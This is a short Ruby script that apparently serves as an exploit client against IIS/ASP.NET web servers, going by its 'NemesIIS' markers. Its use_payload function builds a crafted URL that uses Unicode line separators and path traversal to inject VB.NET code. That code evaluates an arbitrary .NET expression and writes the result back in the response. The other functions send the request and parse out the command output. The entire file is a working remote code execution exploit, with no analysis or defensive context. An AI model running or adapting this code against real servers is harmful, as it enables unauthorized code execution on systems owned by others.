require "net/http"
require "uri"

DEFAULT_COMMAND = "System.Environment.MachineName"

def use_payload (target, dir, command)
  nonce = rand(100000..999999)
  return "#{target}/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Write(%E2%80%9CNEMESIIS-R%E2%80%9D)%E2%80%A8r.Write(%E2%80%9CCE:%E2%80%9D)%E2%80%A8r.Write(#{command})%E2%80%A8r.Headers(%E2%80%9CX-NemesIIS%E2%80%9D)=%E2%80%9C#{nonce}%E2%80%9D%E2%80%A8r.Flush%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8'/.../.../.../.../.../.../.../.../Windows/WinSxS/#{dir}/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..?\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..?x "
end

def send_payload(target, dir, command = DEFAULT_COMMAND)
  command = DEFAULT_COMMAND if command.nil? || command.empty?
  uri = URI.parse(use_payload(target, dir, command))

  response = Net::HTTP.start(
    uri.host,
    uri.port,
    use_ssl: uri.scheme == "https",
    open_timeout: 5,
    read_timeout: 10
  ) do |http|
    http.get(uri.request_uri)
  end

  return {
    target: target,
    dir: dir,
    command: command,
    status: response.code.to_i,
    body: response.body,
    headers: response.to_hash,
    success: response.is_a?(Net::HTTPSuccess)
  }
rescue StandardError
  return {
    status: 500
  }
end

def extract_body(body)
  body.split(":").last
rescue StandardError
  "Unknown command"
end